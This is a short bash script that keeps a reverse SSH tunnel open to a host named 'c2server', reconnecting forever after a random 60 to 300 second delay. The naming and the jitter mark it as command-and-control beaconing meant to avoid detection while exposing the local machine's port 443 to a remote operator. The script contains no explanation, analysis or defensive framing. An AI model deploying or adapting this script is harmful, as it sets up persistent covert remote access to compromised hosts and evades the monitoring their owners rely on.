#!/bin/bash
# Reconnect with random jitter (60-300 seconds)
while true; do
    ssh -R 8443:localhost:443 -N user@c2server
    JITTER=$((RANDOM % 240 + 60))
    sleep $JITTER
done
